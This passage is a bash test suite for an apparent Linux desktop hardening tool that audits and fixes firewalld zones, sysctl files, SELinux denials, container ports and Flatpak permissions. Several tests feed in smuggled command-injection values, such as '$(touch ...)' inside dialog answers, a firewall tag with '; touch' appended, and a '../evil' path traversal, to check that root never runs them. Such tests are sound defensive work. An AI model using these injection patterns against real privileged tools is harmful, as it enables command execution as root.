    UI_PREF=auto; ACTION=audit
    kdialog() { printf '%s\n' "$@" > "$W/explain.txt"; return 1; }
    WAYLAND_DISPLAY=wayland-0 _explain_pkexec && echo "pkexec-explain-continue"
    grep -q 'names <tt>/usr/bin/env</tt>' "$W/explain.txt" && grep -q -- '--dontagain' "$W/explain.txt" \
        && grep -qx -- '--msgbox' "$W/explain.txt" && ! grep -q -- '--yesno' "$W/explain.txt" && echo "pkexec-explained"
    WAYLAND_DISPLAY="" DISPLAY="" _explain_pkexec && echo "pkexec-no-desktop-ok"
    unset -f kdialog

    # Answers from dialogs (run as the desktop user) are never evaluated by
    # root: a fix-list tag is only used when it is an offered finding number,
    # an undo choice only when it is an offered run, and firewall tags only
    # when offered (and quoted).
    review_fixes 'x[$(touch '"$W"'/pwned1)]'
    _choose_fixes() { echo 'x[$(touch '"$W"'/pwned2)]'; }
    run_fix_session
    unset -f _choose_fixes
    mkdir -p "$STATE/evil"; printf '#!/bin/bash\ntouch %s/pwned3\n' "$W" > "$STATE/evil/01-undo.sh"
    mkdir -p "$STATE/undo/20000101-000000"; printf '#!/bin/bash\n# TITLE: t\nset -uo pipefail\ntrue\n' > "$STATE/undo/20000101-000000/01-undo.sh"
    ui_saved="$UI_MODE"; UI_MODE=kde
    _as_desktop_user() { echo "../evil"; }
    ui_choice3() { return 0; }
    run_undo > /dev/null 2>&1
    unset -f ui_choice3
    _as_desktop_user() { echo x >> "$W/kd-calls"; return 3; }
    UI_MODE="$ui_saved"
    rm -rf "$STATE/evil" "$STATE/undo/20000101-000000"
    [[ ! -e "$W/pwned1" && ! -e "$W/pwned2" && ! -e "$W/pwned3" ]] && echo "dialog-answers-not-evaluated"
    ui_checklist() { echo "dhcpv6-client"; echo "port:22/tcp; touch $W/pwned4"; }
    apply_change() { printf '%s\n' "$1" > "$W/fw-script.sh"; printf '%s\n' "$CHANGE_AFTER" > "$W/fw-after.txt"; return 1; }
    fix_firewall_zone FedoraWorkstation "FedoraWorkstation" enp5s0
    ! grep -q 'pwned4' "$W/fw-script.sh" && grep -qF -- '--remove-port=1025-65535/tcp; }' "$W/fw-script.sh" \
        && ! grep -qF -- '--remove-service=dhcpv6-client' "$W/fw-script.sh" && echo "firewall-tags-checked"
    # Unticking an app removes the zone's own port entries for its ports
    # too (KDE Connect's 1714-1764 added by hand next to its service): they
    # get no row of their own. Ticked, they stay.
    ( fwr_zones 'FedoraWorkstation|default,active|default|enp5s0||0|1025-65535/tcp||kdeconnect ssh|1025-65535/tcp 1714-1764/tcp 1714-1764/udp|'
      _have() { [[ "$1" == kdeconnectd ]] || command -v "$1" > /dev/null 2>&1; }
      apply_change() { printf '%s\n' "$1" > "$W/kdc-fw.sh"; printf '%s\n' "${CHANGE_WARN[@]}" > "$W/kdc-warn.txt"; return 1; }
      ui_checklist() { shift; while [[ $# -ge 3 ]]; do printf '%s\n' "$1" >> "$W/kdc-rows"; [[ "$1" == kdeconnect ]] || echo "$1"; shift 3; done; }
      rm -f "$W/kdc-rows"; CHANGE_WARN=(); fix_firewall_zone FedoraWorkstation "FedoraWorkstation" enp5s0
      n1=0; grep -qx kdeconnect "$W/kdc-rows" && ! grep -q '^port:1714' "$W/kdc-rows" \
          && grep -qF -- '--remove-port=1714-1764/tcp; }' "$W/kdc-fw.sh" && grep -qF -- '--remove-port=1714-1764/udp; }' "$W/kdc-fw.sh" \
          && grep -qF -- '--remove-service=kdeconnect; }' "$W/kdc-fw.sh" && grep -qF -- '--remove-port=1025-65535/tcp; }' "$W/kdc-fw.sh" \
          && grep -qF 'No longer reachable from other devices: KDE Connect' "$W/kdc-warn.txt" && n1=1
      ui_checklist() { shift; while [[ $# -ge 3 ]]; do echo "$1"; shift 3; done; }
      CHANGE_WARN=(); fix_firewall_zone FedoraWorkstation "FedoraWorkstation" enp5s0
      [[ $n1 -eq 1 ]] && ! grep -qF -- '--remove-port=1714-1764/' "$W/kdc-fw.sh" && ! grep -qF -- '--remove-service=kdeconnect' "$W/kdc-fw.sh" \
          && grep -qF -- '--remove-port=1025-65535/tcp; }' "$W/kdc-fw.sh" && echo "unticked-app-own-port-entries-removed" )
    # An SSH server on another port than 22: its row names that port and
    # opens it (firewalld's ssh service does not), so narrowing the zone
    # does not end remote logins. A port forwarded by one login (listened on
    # by sshd-session) is not the server's. Unticked, the zone's ssh
    # service goes too.
    # (These listeners have no process here: _daemon_is says which are real.)
    ( _daemon_is() { [[ "$1" == sshd ]]; }
      fwr_zones 'FedoraWorkstation|default,active|default|enp5s0||0|1025-65535/tcp||ssh|1025-65535/tcp|'
      _listeners() { printf 'tcp\t*\t10117\tsshd\t7615\t\ntcp\t*\t5555\tsshd-session\t7700\t\ntcp\t127.0.0.1\t2022\tsshd\t7615\tlo\n'; }
      apply_change() { printf '%s\n' "$1" > "$W/sshp-fw.sh"; return 1; }
      ui_checklist() { shift; while [[ $# -ge 3 ]]; do printf '%s|%s\n' "$1" "$(_ui_item_part "$2" 0)" >> "$W/sshp-rows"; echo "$1"; shift 3; done; }
      rm -f "$W/sshp-rows"; fix_firewall_zone FedoraWorkstation "FedoraWorkstation" enp5s0
      n1=0; grep -qxF 'ssh|SSH logins to this PC (port 10117)' "$W/sshp-rows" && grep -qF -- '--add-port=10117/tcp' "$W/sshp-fw.sh" \
          && ! grep -qF -- '--add-port=5555/tcp' "$W/sshp-fw.sh" && ! grep -qF -- '--add-port=2022/tcp' "$W/sshp-fw.sh" \
          && ! grep -qF -- '--remove-service=ssh' "$W/sshp-fw.sh" && grep -qF -- '--remove-port=1025-65535/tcp; }' "$W/sshp-fw.sh" && n1=1
      ui_checklist() { shift; while [[ $# -ge 3 ]]; do [[ "$1" == ssh ]] || echo "$1"; shift 3; done; }
      fix_firewall_zone FedoraWorkstation "FedoraWorkstation" enp5s0
      [[ $n1 -eq 1 ]] && ! grep -qF -- '--add-port=10117/tcp' "$W/sshp-fw.sh" && grep -qF -- '--remove-service=ssh; }' "$W/sshp-fw.sh" \
          && echo "ssh-row-keeps-the-port-in-use"
      # On port 22 too, the zone's own 22/tcp entry goes with the row.
      fwr_zones 'FedoraWorkstation|default,active|default|enp5s0||0|1025-65535/tcp||ssh|1025-65535/tcp 22/tcp|'
      _listeners() { printf 'tcp\t*\t22\tsshd\t600\t\n'; }
      ui_checklist() { shift; while [[ $# -ge 3 ]]; do echo "$1" >> "$W/sshp-rows"; [[ "$1" == ssh ]] || echo "$1"; shift 3; done; }
      rm -f "$W/sshp-rows"; fix_firewall_zone FedoraWorkstation "FedoraWorkstation" enp5s0
      ! grep -qx 'port:22/tcp' "$W/sshp-rows" && grep -qF -- '--remove-port=22/tcp; }' "$W/sshp-fw.sh" \
          && grep -qF -- '--remove-service=ssh; }' "$W/sshp-fw.sh" && echo "ssh-row-own-port-entry-removed"
      _listeners() { printf 'tcp\t*\t22\tsshd\t600\t\ntcp\t*\t10117\tsshd\t600\t\n'; }
      _fwr_reset; a=$(_fwr_load; _ssh_ports)
      _listeners() { :; }
      _fwr_reset; b=$(_fwr_load; _ssh_ports)
      [[ "$a" == "22/tcp 10117/tcp" && "$b" == "22/tcp" ]] && echo "ssh-ports-found" )
    # Let in only from single devices and this PC's own containers: limited.
    # From the home network, from anywhere, or by a way not sure: still open.
    ( ip() { [[ "$*" == "-o route show proto kernel" ]] || return 0
          printf '10.88.0.0/16 dev podman0 scope link src 10.88.0.1 \n192.168.1.0/24 dev enp5s0 scope link src 192.168.1.50 \n'; }
      out=""
      while IFS='|' read -r src what; do
          _FWR_W=([1]=$'target\ttrusted\t\tipv4\t'"${src}"$'\t'"${what}"$'\n')
          if _fwr_own_only 1; then out+="own "; else out+="no "; fi
      done <<< $'10.88.0.0/16|target ACCEPT\n10.88.0.0/16,192.168.1.5/32|x\n192.168.1.5/32|x\n10.88.0.0/16,192.168.1.0/24|x\nany|x\nany except 10.88.0.0/16|x\n10.88.0.0/16|x (maybe)'
      _FWR_W=(); _fwr_own_only 1 || out+="none"
      fwr_zones 'public|default|default|enp5s0||0|||ssh||'
      eval "$(declare -f _fwr_run | sed '1s/_fwr_run/_fwr_run_zones/')"
      _fwr_run() { _fwr_run_zones; printf 'L\t1\topen\t0\nW\t1\ttarget\ttrusted\t\tipv4\t10.88.0.0/16\ttarget ACCEPT\nL\t2\topen\t0\nW\t2\tzone\tpublic\tenp5s0\tboth\tany\tport 81/tcp\n'; }
      _listeners() { printf 'tcp\t*\t80\thttpd\t1\t\ntcp\t*\t81\thttpd\t2\t\n'; }
      _fwr_load
      [[ "$out" == "own own no no no no no none" && "$(_fwr_verdict 1) $(_fwr_verdict 2)" == "limited open" ]] && echo "own-containers-only-is-not-reachable" )
    # A known program on a port no row stands for (Spotify) gets a row; one
    # whose port a row has (Steam, KDE Connect in a range, mDNS) does not.
    ( fwr_zones 'FedoraWorkstation|default,active|default|enp5s0||0|1025-65535/tcp 1025-65535/udp|||1025-65535/tcp 1025-65535/udp|'
      eval "$(declare -f _fwr_run | sed '1s/_fwr_run/_fwr_run_zones/')"
      _fwr_run() { local i; _fwr_run_zones; for i in 1 2 3 4 5 6 7 8; do printf 'L\t%s\topen\t0\nW\t%s\tzone\tFedoraWorkstation\tenp5s0\tboth\tany\tport 1025-65535\n' "$i" "$i"; done; }
      _have() { [[ "$1" == kdeconnectd ]] || command -v "$1" > /dev/null 2>&1; }
      _steam_installed() { return 0; }
      _listeners() { printf '%s\t*\t%s\t%s\t900\t\n' tcp 57621 spotify udp 27036 steam tcp 27036 steam tcp 1716 kdeconnectd udp 5353 spotify udp 40404 avahi-daemon udp 3702 wsdd tcp 47990 sunshine; }
      USE_SHARING=1
      apply_change() { return 1; }
      ui_checklist() { shift; while [[ $# -ge 3 ]]; do echo "$1=$3" >> "$W/known-rows"; shift 3; done; }
      rm -f "$W/known-rows"; fix_firewall_zone FedoraWorkstation "FedoraWorkstation" enp5s0
      [[ "$(grep '^port:' "$W/known-rows" | sort | paste -sd' ')" == "port:3702/udp=off port:47990/tcp=off port:57621/tcp=off" ]] && echo "known-program-own-port-listed" )
    # ss fails: the ports were not checked, which is not "nothing open", and
    # no firewall fix goes ahead.
    ( ss() { return 1; }
      CURRENT_CHECK=check_listening_services; CHECK_SKIPPED=(); F_TITLE=()
      _fwr_reset; check_listening_services
      [[ "${CHECK_SKIPPED[check_listening_services]:-}" == *"could not list the open ports"* && ${#F_TITLE[@]} -eq 0 ]] \
          && [[ "$(_FWR_LAN=enp5s0; _fwr_unverifiable)" == *"could not be listed"* ]] && echo "ss-failure-is-not-nothing-open" )
    # Podman binds its containers' network to trusted: no other device has
    # those addresses, so it is no problem. The home network there is.
    ( _have() { return 0; }
      _fw_running() { return 0; }
      _lan_ifaces() { echo enp5s0; }
      ip() { [[ "$*" == "-o route show proto kernel" ]] || return 0
          printf '10.88.0.0/16 dev podman0 scope link src 10.88.0.1 \n192.168.1.0/24 dev enp5s0 scope link src 192.168.1.50 metric 100 \n10.89.0.0/16 dev podman1 scope link src 10.89.0.1 \n10.89.4.0/24 dev wlp3s0 scope link src 10.89.4.7 \n10.8.0.0/24 dev tap0 scope link src 10.8.0.2 \n'; }
      CURRENT_CHECK=check_firewall; FWR_FAKE_DEF=public; out=""
      for src in 10.88.0.0/16 192.168.1.0/24 '10.88.0.0/16 192.168.1.0/24' 10.0.0.0/8 10.89.0.0/16 10.8.0.0/24 '192.168.1.5 10.88.0.0/16'; do
          F_SEV=(); F_TITLE=(); F_DETAIL=(); CHECK_NOTE=()
          fwr_zones "trusted|active|ACCEPT||${src}|0|||||" 'public|default,active|default|enp5s0||0|||ssh||'
          check_firewall
          out+="${#F_TITLE[@]}${F_SEV[0]:-} "
      done
      [[ "$out" == "0 1high 1high 1high 1high 1high 1low " ]] && echo "own-container-network-not-wide" )
    # A shared connection (NetworkManager's nm-shared: target ACCEPT, but a
    # last rule rejects the rest) does not accept everything; the same zone
    # without that rule does.
    ( _have() { return 0; }
      _fw_running() { return 0; }
      _lan_ifaces() { echo enp5s0; }
      F_SEV=(); F_TITLE=(); F_DETAIL=(); CHECK_NOTE=(); CURRENT_CHECK=check_firewall
      FWR_FAKE_DEF=public
      fwr_zones 'nm-shared|active,restclosed|ACCEPT|enp5s0||0|||dhcp dns ssh||icmp ipv6-icmp' 'public|default|default|||0|||ssh||'
      check_firewall
      n1=${#F_TITLE[@]}
      fwr_zones 'nm-shared|active|ACCEPT|enp5s0||0|||dhcp dns ssh||icmp ipv6-icmp' 'public|default|default|||0|||ssh||'
      check_firewall
      [[ $n1 -eq 0 && ${#F_TITLE[@]} -eq 1 && "${F_DETAIL[0]}" == *"zone 'nm-shared' accepts all incoming connections"* ]] \
          && echo "shared-connection-not-wide" )
    # A wide zone counted as open only because of a rule outside what the
    # helper reads: the finding names that rule.
    ( fwr_zones 'FedoraWorkstation|default,active|default|enp5s0||0|1025-65535/tcp||ssh|1025-65535/tcp|' \
          'U|zone:FedoraWorkstation|outside|ip filter|INPUT|5|tcp dport 2222 xt match time counter drop'
      _have() { return 0; }
      _fw_running() { return 0; }
      _lan_ifaces() { echo enp5s0; }
      F_SEV=(); F_TITLE=(); F_DETAIL=(); CHECK_NOTE=(); CURRENT_CHECK=check_firewall
      check_firewall
      [[ "${F_TITLE[0]:-}" == "The firewall lets in far more than this PC needs" \
         && "${F_DETAIL[0]}" == *"This tool does not understand some of your firewall rules, so it counts these port ranges as open: zone 'FedoraWorkstation': rule 5 in table ip filter, chain INPUT (tcp dport 2222 xt match time counter drop) is outside what this tool reads."* ]] \
          && echo "zone-outside-rule-named" )
    : > "$W/fw-script.sh"
    ui_checklist() { return 1; }
    fix_firewall_zone FedoraWorkstation "FedoraWorkstation" enp5s0; rc=$?
    [[ $rc -eq 1 && ! -s "$W/fw-script.sh" ]] && echo "firewall-cancel-cancels"
    # A port entry is in 1-65535, a range low to high, without leading zeros.
    ! _fw_port_entry 99999/tcp && ! _fw_port_entry 0/tcp && ! _fw_port_entry 9000-8990/tcp && ! _fw_port_entry 65000-65536/udp \
        && ! _fw_port_entry 080/tcp && ! _fw_port_entry 80-090/tcp && ! _fw_port_entry 00080/tcp \
        && _fw_port_entry 65535/tcp && _fw_port_entry 8990-9000/tcp && _fw_port_entry 80/tcp && echo "port-entry-out-of-span-refused"
    # A ticked range is open already only when the kept entries hold every
    # port of it; a kept entry inside it is replaced by it, one reaching
    # past it is not.
    _fz_covered "47990-47999/udp 48000-48010/udp" 47998 48000 udp && ! _fz_covered "47998/udp 48000/udp" 47998 48000 udp \
        && ! _fz_covered "47998-48000/tcp" 47998 48000 udp && _fz_inside 47998/udp 47998 48000 udp \
        && ! _fz_inside 47990-47999/udp 47998 48000 udp && ! _fz_inside 47999/tcp 47998 48000 udp \
        && echo "zone-ticked-range-cover-and-inside"
    unset -f ui_checklist apply_change

    # sysctl files count in systemd-sysctl's order: by file name across the
    # folders, a name in /etc hiding the same name in /usr.
    AUDIT_ROOT="$W/sysroot"
    mkdir -p "$W/sysroot/etc/sysctl.d" "$W/sysroot/usr/lib/sysctl.d"
    echo 'fs.protected_symlinks = 0' > "$W/sysroot/etc/sysctl.d/10-local.conf"
    echo 'fs.protected_symlinks = 0' > "$W/sysroot/usr/lib/sysctl.d/90-image.conf"
    echo 'fs/protected_symlinks=0' > "$W/sysroot/usr/lib/sysctl.d/95-hidden.conf"
    echo '# emptied on purpose' > "$W/sysroot/etc/sysctl.d/95-hidden.conf"
    [[ "$(_sysctl_source fs.protected_symlinks)" == /usr/lib/sysctl.d/90-image.conf ]] && echo "sysctl-source-order"
    # A name linked to /dev/null masks it; /etc/sysctl.conf counts at the
    # place of the 99-sysctl.conf link that reads it.
    AUDIT_ROOT="$W/sysroot2"
    mkdir -p "$W/sysroot2/etc/sysctl.d" "$W/sysroot2/usr/lib/sysctl.d"
    echo 'kernel.unprivileged_bpf_disabled = 0' > "$W/sysroot2/usr/lib/sysctl.d/50-weak.conf"
    ln -sfn /dev/null "$W/sysroot2/etc/sysctl.d/50-weak.conf"
    [[ -z "$(_sysctl_source kernel.unprivileged_bpf_disabled)" ]] && echo "sysctl-mask-honoured"
    echo 'fs.protected_fifos = 1' > "$W/sysroot2/etc/sysctl.conf"
    ln -sfn ../sysctl.conf "$W/sysroot2/etc/sysctl.d/99-sysctl.conf"
    echo 'fs.protected_fifos = 0' > "$W/sysroot2/etc/sysctl.d/99-zz-games.conf"
    [[ "$(_sysctl_source fs.protected_fifos)" == /etc/sysctl.d/99-zz-games.conf ]] && echo "sysctl-conf-in-place"
    AUDIT_ROOT="$FX"

    # SELinux denials are counted once: from the journal's audit records,
    # else the larger of kernel messages and auditd's log (ausearch).
    mkdir -p "$W/bin-avc"
    cat > "$W/bin-avc/journalctl" << 'EOF'
#!/bin/bash
case "$*" in
  *_TRANSPORT=audit*) n=${AVC_AUDIT:-0} ;;
  "-k -b --no-pager -q") n=${AVC_KERNEL:-0} ;;
  *) n=0 ;;
esac
for ((i = 0; i < n; i++)); do echo "avc:  denied  { read }"; done
EOF
    cat > "$W/bin-avc/ausearch" << 'EOF'
#!/bin/bash
[[ "$*" == "-m AVC,USER_AVC -ts boot" ]] || exit 1
for ((i = 0; i < ${AVC_AUSEARCH:-0}; i++)); do echo "type=AVC msg=audit(1.2:3): avc:  denied  { read }"; done
EOF
    chmod 755 "$W/bin-avc/journalctl" "$W/bin-avc/ausearch"
    (
        export PATH="$W/bin-avc:$PATH"
        [[ "$(export AVC_AUDIT=3 AVC_KERNEL=3; _avc_denials)" == 3 ]] \
            && [[ "$(export AVC_KERNEL=2; _avc_denials)" == 2 ]] \
            && [[ "$(export AVC_KERNEL=1 AVC_AUSEARCH=4; _avc_denials)" == 4 ]] \
            && [[ "$(_avc_denials)" == 0 ]] && echo "avc-count-sources"
    )

    # Rootless Podman: each port is judged by the firewall rule of its own
    # protocol, reported apart from Docker, and never offered Docker's fix.
    (
        F_SEV=(); F_CHECK=(); F_TITLE=(); F_DETAIL=(); F_MANUAL=(); F_FIX=(); F_STATE=()
        F_NOW=(); F_AFTER=(); F_WARN=(); F_VERIFY=(); F_RECHECK=()
        FINDINGS_FILE=""; DESKTOP_USER="$U"; USE_DEV=1; CURRENT_CHECK=check_containers
        _unit_active() { return 1; }    # Docker installed, not running
        _user_out() { printf 'game\t0.0.0.0:27015->27015/udp\nweb\t0.0.0.0:8080->80/tcp\n'; }
        _reachable() { [[ "$1/$3" == udp/27015 ]]; }
        check_containers
        for i in "${!F_TITLE[@]}"; do printf '%s|%s|%s\n' "${F_TITLE[$i]}" "${F_FIX[$i]}" "${F_DETAIL[$i]//$'\n'/ }"; done > "$W/rootless.txt"
        ! grep -qF "fix_docker_default_ip" "$W/rootless.txt" && ! grep -qF "0.0.0.0" "$W/rootless.txt" \
            && [[ "${CHECK_NOTE["check_containers"]}" == *"Rootless containers of ${U} that publish ports: game: 0.0.0.0:27015; web: 0.0.0.0:8080. "* ]] \
            && echo "rootless-only-named-no-docker-fix"
    )

    # undo-all.sh runs every step, newest first, in a folder with a space.
    mkdir -p "$W/ua dir"
    for n in 01 02; do
        printf '#!/usr/bin/env bash\n# TITLE: step %s\nset -uo pipefail\necho %s >> %q\n' "$n" "$n" "$W/ua-order" > "$W/ua dir/${n}-undo.sh"
    done
    _write_undo_all "$W/ua dir"
    bash "$W/ua dir/undo-all.sh" --yes > /dev/null 2>&1
    [[ "$(paste -sd, "$W/ua-order")" == "02,01" && -f "$W/ua dir/01-undo.done" ]] && echo "undo-all-ok"

    # Containers. Plans come from a fake "podman inspect" (one JSON file per
    # case); unsafe cases stay manual with a reason, a podman run container
    # is replaced by a new one while the old one is kept (stopped, renamed),
    # and compose files get their port lines changed as their owner.
    (
        mkdir -p "$W/ctr/bin" "$W/ctr/proj"; chmod 755 "$W/ctr" "$W/ctr/proj"
        printf 'services:\n  ollama:\n    ports:\n      - "11434:11434"   # api\n' > "$W/ctr/proj/compose.yml"
        printf 'services:\n  ollama:\n    ports:\n      - 0.0.0.0:11434:11434\n' > "$W/ctr/proj/override.yml"
        chown -R "$U" "$W/ctr/proj"
        python3 -I - "$W/ctr" << 'PY'
import json, sys
d = sys.argv[1]
def ctr(cmd, binds=None, labels=None, cmdargs=None, mounts=None, restart="always"):
    return [{"Name": "ollama", "Id": "a" * 64, "ImageName": "docker.io/library/img:latest",
             "Config": {"Labels": labels or {}, "CreateCommand": cmd, "Cmd": cmdargs or ["serve"]},
             "HostConfig": {"PortBindings": binds or {"11434/tcp": [{"HostIp": "", "HostPort": "11434"}]},
                            "RestartPolicy": {"Name": restart}},
             "Mounts": mounts or [{"Type": "volume", "Name": "models"}]}]
base = ["podman", "run", "--name", "ollama", "--restart", "always", "-p", "11434:11434", "-v", "models:/m"]
cases = {
    "run": ctr(base + ["img", "serve", "-p", "9"], cmdargs=["serve", "-p", "9"]),
    "rm": ctr(base[:2] + ["--rm"] + base[2:] + ["img"]),
    "bare": ctr(["podman", "run", "--name", "ollama", "-p", "11434", "img"], binds={"11434/tcp": [{"HostIp": "", "HostPort": "40001"}]}),
    "dp": ctr(["podman", "run", "--name", "ollama", "-dp", "11434:11434", "img"]),
    "noname": ctr(["podman", "run", "-p", "11434:11434", "img"]),
    "relvol": ctr(base[:-2] + ["-v", "./data:/data", "img"]),
    "unit": ctr(base + ["img"], labels={"PODMAN_SYSTEMD_UNIT": "ollama.service"}),
    "dv": ctr(["podman", "run", "--name", "ollama", "-dv", "./x:/x", "-p", "11434:11434", "img"]),
    "envvar": ctr(base + ["-e", "TOKEN", "img"]),
    "range": ctr(["podman", "run", "--name", "ollama", "-p", "11434-11435:11434-11435", "img"],
                 binds={"11434/tcp": [{"HostIp": "", "HostPort": "11434"}], "11435/tcp": [{"HostIp": "", "HostPort": "11435"}]}),
}
pc = {"PODMAN_SYSTEMD_UNIT": "podman-compose@hon.service", "com.docker.compose.project": "hon",
      "com.docker.compose.service": "ollama", "com.docker.compose.project.working_dir": d + "/proj"}
cases["compose"] = ctr(["podman", "run"], labels=dict(pc, **{"com.docker.compose.project.config_files": "compose.yml,override.yml"}))
web = ctr(["podman", "run"], labels=dict(pc, **{"com.docker.compose.service": "web", "com.docker.compose.project.config_files": "compose.yml,override.yml"}),
          binds={"8080/tcp": [{"HostIp": "", "HostPort": "8080"}]})
web[0]["Name"], web[0]["Id"] = "web", "b" * 64
cases["web"] = web
for k, v in cases.items():
    json.dump(v, open("%s/%s.json" % (d, k), "w"))
PY
        cat > "$W/ctr/bin/podman" << PODMAN
#!/bin/bash
echo "podman \$*" >> "$W/ctr/calls"
j="\$CTR_JSON"; [[ " \$* " == *" web "* ]] && j=web
case "\$*" in
  *ollama-before-fix*) [[ "\$*" == *.Id* ]] && exit 1 ;;
  *.Id*) [[ "\$j" == web ]] && printf 'b%.0s' {1..64} || printf 'a%.0s' {1..64}; echo ;;
  *.State.Running*) echo true ;;
  *--format*) echo "[127.0.0.1]" ;;
  "container exists"*) exit 1 ;;
  inspect*) cat "$W/ctr/\$j.json" ;;
esac
exit 0
PODMAN
        chmod 755 "$W/ctr/bin/podman"
        export PATH="$W/ctr/bin:$PATH"
        _compose_cmd() { echo "echo compose-up"; }
        local_reason() { { CTR_JSON="$1" _ctr_fixable podman ollama > /dev/null; } 2>&1; }
        [[ "$(local_reason rm)" == *--rm* && "$(local_reason bare)" == *"random port"* && "$(local_reason dp)" == *combines* \
           && "$(local_reason noname)" == *"no --name"* && "$(local_reason relvol)" == *"relative path ./data"* \
           && "$(local_reason unit)" == *"systemd unit ollama.service"* && "$(local_reason dv)" == *combines* \
           && "$(local_reason envvar)" == *"TOKEN from the shell"* && "$(local_reason range)" == *"port range"* ]] && echo "ctr-unsafe-cases-manual"

        ui_checklist() { return 0; }    # nothing Expected: every container is fixed
        apply_change() { printf '%s\n--\n%s\n' "$1" "$2" > "$W/ctr/fix.txt"; }
        CTR_JSON=run fix_containers_localhost 0 "podman|ollama"
        grep -qx "podman run --detach --name ollama --restart always -p 127.0.0.1:11434:11434 -v models:/m img serve -p 9" "$W/ctr/fix.txt" \
            && grep -q "^podman rename ollama ollama-before-fix || { podman start ollama; exit 1; }" "$W/ctr/fix.txt" && grep -qx "podman update --restart=no ollama-before-fix" "$W/ctr/fix.txt" \
            && grep -q "podman rename ollama-before-fix ollama" "$W/ctr/fix.txt" && grep -q "podman update --restart=always ollama" "$W/ctr/fix.txt" \
            && grep -q 'still publishes on all interfaces' "$W/ctr/fix.txt" && ! grep -q '^podman rm -f ollama-before-fix' "$W/ctr/fix.txt" \
            && echo "ctr-run-kept-old"
        # A rollback after a failure before the rename touches nothing: the
        # kept copy is not the original (here: missing), so no rm/rename.
        : > "$W/ctr/calls"
        bash -c "$(sed -n '/^--$/,$p' "$W/ctr/fix.txt" | sed 1d)" > /dev/null 2>&1
        ! grep -qE 'podman (rm|rename|start|update)' "$W/ctr/calls" && echo "ctr-rollback-touches-nothing"
        # Docker's default: the undo restores daemon.json and restarts Docker
        # only when the fix backed it up, and before services are recreated.
        apply_change() { printf '%s\n--\n%s\n' "$1" "$2" > "$W/ctr/dflt.txt"; }
        CTR_JSON=compose fix_containers_localhost 1 "podman|ollama"
        u=$(sed -n '/^--$/,$p' "$W/ctr/dflt.txt")
        [[ "$(grep -B3 'systemctl try-restart docker.service' <<< "$u" | head -1)" == "if [ -e "* ]] \
            && [[ $(grep -n 'try-restart docker' <<< "$u" | cut -d: -f1) -lt $(grep -n 'compose-up -p' <<< "$u" | head -1 | cut -d: -f1) ]] \
            && echo "ctr-docker-undo-gated"

        # podman-compose labels (relative file names, its own systemd unit):
        # both files are edited as their owner and the service recreated.
        export CTR_JSON=compose
        apply_change() { bash -c "set -euo pipefail
$1"; }
        fix_containers_localhost 0 "podman|ollama" > "$W/ctr/up.txt" 2>&1
        grep -qF -- '- "127.0.0.1:11434:11434"   # api' "$W/ctr/proj/compose.yml" && grep -qF -- '- 127.0.0.1:11434:11434' "$W/ctr/proj/override.yml" \
            && [[ "$(stat -c %U "$W/ctr/proj/compose.yml")" == "$U" ]] \
            && grep -q "compose-up -p hon -f $W/ctr/proj/compose.yml -f $W/ctr/proj/override.yml up -d --no-deps --force-recreate ollama" "$W/ctr/up.txt" \
            && echo "ctr-compose-all-files"
        # A port in another form, or a variable from the shell, stays manual.
        printf 'services:\n  ollama:\n    ports: ["11434:11434"]\n' > "$W/ctr/proj/override.yml"
        r1=$(local_reason compose)
        printf 'services:\n  ollama:\n    ports:\n      - 11434:11434\n    volumes:\n      - ${MODELS}:/m\n' > "$W/ctr/proj/override.yml"
        r2=$(local_reason compose)
        printf 'MODELS=/srv/models\n' > "$W/ctr/proj/.env"; chmod 644 "$W/ctr/proj/.env"
        r3=$(local_reason compose)
        printf 'services:\n  ollama:\n    ports:\n      - "[::]:11434:11434"\n' > "$W/ctr/proj/override.yml"
        r4=$(local_reason compose)
        [[ "$r1" == *"in a form the tool does not change"* && "$r2" == *'${MODELS}'* && -z "$r3" \
           && "$r4" == *"in a form the tool does not change"* ]] && echo "ctr-compose-manual-forms"
        # Two services from one compose file: the file is backed up once,
        # both edits come before the first recreate, and the undo recreates
        # a service only when the fix got to it.
        printf 'services:\n  ollama:\n    ports:\n      - "11434:11434"\n  web:\n    ports:\n      - 8080:80\n' > "$W/ctr/proj/compose.yml"
        printf 'services: {}\n' > "$W/ctr/proj/override.yml"
        apply_change() { printf '%s\n--\n%s\n' "$1" "$2" > "$W/ctr/two.txt"; printf '%s\n' "${CHANGE_WARN[@]}" > "$W/ctr/two-warn.txt"; }
        CTR_JSON=compose fix_containers_localhost 0 "podman|ollama" "podman|web"
        [[ $(grep -c "compose.yml.absent" "$W/ctr/two.txt") -eq 2 ]] \
            && [[ $(grep -n 'sed -E -i' "$W/ctr/two.txt" | tail -1 | cut -d: -f1) -lt $(grep -n "compose-up -p" "$W/ctr/two.txt" | head -1 | cut -d: -f1) ]] \
            && [[ $(grep -c '^if \[ -e .*compose-up-' "$W/ctr/two.txt") -eq 2 ]] && echo "ctr-compose-shared-file"
        # The compose files are a normal account's and root starts what
        # they say: the confirmation says so, naming the account.
        grep -q "^runs another account's files|" "$W/ctr/two-warn.txt" \
            && grep -qF "files of ${U} in $W/ctr/proj" "$W/ctr/two-warn.txt" && echo "ctr-other-account-warned"
    )

    # Flatpak: apps graded by how likely a restriction breaks them; the
    # low-risk preset selects only those, and "all files" becomes home.
    (
        [[ "$(_flatpak_break_risk com.visualstudio.code escape,host)" == high* \
           && "$(_flatpak_break_risk org.kde.okular host)" == low* \
           && "$(_flatpak_break_risk org.example.Unknown host)" == medium* ]] && echo "flatpak-risk-graded"
        ui_radiolist() { echo low; }
        ui_checklist() { shift; while [[ $# -ge 3 ]]; do [[ $3 == on ]] && echo "$1"; shift 3; done; }
        apply_change() { printf '%s\n' "$1" > "$W/fp-fix.txt"; }
        # The desktop user overrides one system app (Flatseal): restricted there too.
        DESKTOP_USER="$U"; _as_desktop_user() { _as_user "$DESKTOP_USER" "$@"; }
        runuser -u "$U" -- mkdir -p "$UH/.local/share/flatpak/overrides"
        runuser -u "$U" -- sh -c 'printf "[Context]\nfilesystems=host;\n" > "$1"' sh "$UH/.local/share/flatpak/overrides/org.kde.okular"
        fix_flatpak_restrict "system|com.visualstudio.code|escape,host" "system|org.kde.okular|host" "system|org.kde.gwenview|hostro" "system|org.kde.haruna|hostos"
        grep -q 'flatpak override --system .*--filesystem=home org.kde.okular' "$W/fp-fix.txt" \
            && grep -q -- '--filesystem=home:ro org.kde.gwenview' "$W/fp-fix.txt" \
            && grep -q -- '--nofilesystem=host-os --nofilesystem=host-etc org.kde.haruna' "$W/fp-fix.txt" \
            && ! grep -q -- '--filesystem=home.* org.kde.haruna' "$W/fp-fix.txt" \
